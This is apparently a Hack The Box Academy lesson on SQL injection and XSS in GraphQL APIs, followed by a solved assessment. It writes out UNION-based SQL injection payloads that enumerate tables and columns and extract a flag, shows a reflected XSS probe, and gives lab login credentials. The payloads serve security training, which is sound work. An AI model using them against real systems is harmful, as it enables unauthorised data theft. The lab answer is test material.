
---
One of the most common web vulnerabilities are injection attacks such as [SQL Injection](https://academy.hackthebox.com/module/details/33), [Cross-Site Scripting (XSS)](https://academy.hackthebox.com/module/details/103), and [Command Injection](https://academy.hackthebox.com/module/details/109). Like all web applications, GraphQL implementations can also be vulnerable to these issues.

---
## SQL Injection

Since GraphQL is a query language, the most common use case is fetching data from some kind of storage, typically a database. As SQL databases are one of the most predominant forms of databases, SQL injection vulnerabilities can inherently occur in GraphQL APIs that do not properly sanitize user input from arguments in the SQL queries executed by the backend. Therefore, we should carefully investigate all GraphQL queries, check whether they support arguments, and analyze these arguments for potential SQL injections.

Using the introspection query discussed earlier and some trial-and-error, we can identify that the backend supports the following queries that require arguments:

- `post`
- `user`
- `postByAuthor`

To identify if a query requires an argument, we can send the query without any arguments and analyze the response. If the backend expects an argument, the response contains an error that tells us the name of the required argument. For instance, the following error message tells us that the `postByAuthor` query requires the `author` argument:

![GraphQL request and response. Request: POST to /graphql querying postByAuthor for id and title. Response: HTTP 400 Bad Request, error message states "postByAuthor" argument "author" of type "String" is required but not provided.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/271/sqli_1.png)

After supplying the `author` argument, the query is executed successfully:

![GraphQL request and response. Request: POST to /graphql querying postByAuthor with author "admin" for id and title. Response: HTTP 200 OK, returns posts with ids and titles "Lorem ipsum 1" and "Lorem ipsum 2".](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/271/sqli_2.png)

We can now investigate whether the `author` argument is vulnerable to SQL injection. For instance, if we try a basic SQL injection payload, the query does not return any result:

![GraphQL request and response. Request: POST to /graphql querying postByAuthor with author "admin --" for id and title. Response: HTTP 200 OK, returns postByAuthor as null.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/271/sqli_3.png)

Let us move on to the `user` query. If we try the same payload there, the query still returns the previous result, indicating a SQL injection vulnerability:

![GraphQL request and response. Request: POST to /graphql querying user with username "htb-stdnt --" for uuid, username, and role. Response: HTTP 200 OK, returns user with uuid "1", username "htb-stdnt", and role "user".](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/271/sqli_4.png)

If we simply inject a single quote, the response contains a SQL error, confirming the vulnerability:

![GraphQL request and response. Request: POST to /graphql querying user with username "htb-stdnt" for uuid, username, and role. Response: HTTP 200 OK, error message indicates a SQL syntax error near "htb-stdnt".](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/271/sqli_5.png)

Since the SQL query is displayed in the SQL error, we can construct a UNION-based SQL injection query to exfiltrate data from the SQL database. Remember that the database may contain data that cannot be queried through the GraphQL API. As such, we should check for any sensitive data in the database that we can access.

To construct a UNION-based SQL injection payload, let us take another look at the results of the introspection query:

https://graphql-kit.com/graphql-voyager/

![GraphQL schema diagram with three tables: Query, UserObject, and PostObject. Query includes users, posts, user, postByAuthor, and post. UserObject fields: uuid, id, username, password, role, msg, posts. PostObject fields: uuid, id, title, body, category, authorId, author. Arrows show relationships.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/271/info_5.png)

The vulnerable `user` query returns a `UserObject`, so let us focus on that object. As we can see, the object consists of six fields and a link (`posts`). The fields correspond to columns in the database table. As such, our UNION-based SQL injection payload needs to contain six columns to match the number of columns in the original query. Furthermore, the fields we specify in our GraphQL query correspond to the columns returned in the response. For instance, since the `username` is a `UserObject's` third field, querying for the `username` will result in the third column of our UNION-based payload being reflected in the response.

As the GraphQL query only returns the first row, we will use the [GROUP_CONCAT](https://mariadb.com/kb/en/group_concat/) function to exfiltrate multiple rows at a time. This enables us to exfiltrate all table names in the current database with the following payload:

```graphql
{   user(username: "x' UNION SELECT 1,2,GROUP_CONCAT(table_name),4,5,6 FROM information_schema.tables WHERE table_schema=database()-- -") {    
		username  
	} 
}
```

The response contains all table names concatenated in the `username` field:

```graphql
{   
	"data": {
	    "user": {
	          "username": "user,secret,post"    
	    }  
	} 
}
```

Since this is a SQL injection vulnerability, similar to any other web application, we can utilize all SQL payloads and attack vectors to enumerate column names and ultimately exfiltrate data. For more details on exploiting SQL injections, check out the [SQL Injection Fundamentals](https://academy.hackthebox.com/module/details/33) and [Advanced SQL Injections](https://academy.hackthebox.com/module/details/188) modules.

---
## Cross-Site Scripting (XSS)

XSS vulnerabilities can occur if GraphQL responses are inserted into the HTML page without proper sanitization. Similar to the above SQL injection vulnerability, we should investigate any GraphQL arguments for potential XSS injection points. However, in this case, neither queries return an XSS payload:

![GraphQL request and response. Request: POST to /graphql querying user with username containing a script tag for uuid, username, and role. Response: HTTP 200 OK, returns user as null.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/271/xss_1.png)

XSS vulnerabilities can also occur if invalid arguments are reflected in error messages. Let us examine the `post` query, which requires an integer ID as an argument. If we instead submit a string argument containing an XSS payload, we can see that the XSS payload is reflected without proper encoding in the GraphQL error message:

![GraphQL request and response. Request: POST to /graphql querying post with id containing a script tag for id, title, body, category, and author username. Response: HTTP 400 Bad Request, error message indicates invalid id value, expected type "Int".](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/271/xss_2.png)

However, if we attempt to trigger the URL from the corresponding GET parameter by accessing the URL `/post?id=<script>alert(1)</script>`, we can observe that the page simply breaks, and the XSS payload is not triggered.


# Assessment

### Exploit the SQL injection vulnerability to exfiltrate data from the database. What is the flag you find?

>Authenticate to with user "htb-stdnt" and password "AcademyStudent!"


**Answer:** Using this below query provides insight to the tables:

```graphql
{ query: user(username: "x' UNION SELECT 1,2,GROUP_CONCAT(table_name),4,5,6 FROM information_schema.tables WHERE table_schema=database()-- -") { uuid username role } }
```

There is a flag table:

```graphql
{ 
	"data": { 
		"query": { 
			"uuid": "1", 
			"username": "user,secret,flag,post", 
			"role": "5" 
		} 
	} 
}
```

Queried the flag table columns with this:

```graphql
{
  query: user(username: "x' UNION SELECT 1,2,GROUP_CONCAT(column_name),4,5,6 FROM information_schema.columns WHERE table_schema=database() AND table_name='flag'-- -") {
    uuid
    username
    role
  }
}
```

revels  it to be:

```graphql
{
  "data": {
    "query": {
      "uuid": "1",
      "username": "id,flag",
      "role": "5"
    }
  }
}
```

Retrieved the flag with this query:

```graphql
{
  query: user(username: "x' UNION SELECT 1,2,GROUP_CONCAT(flag),4,5,6 FROM flag-- -") {
    uuid
    username
    role
  }
}
```

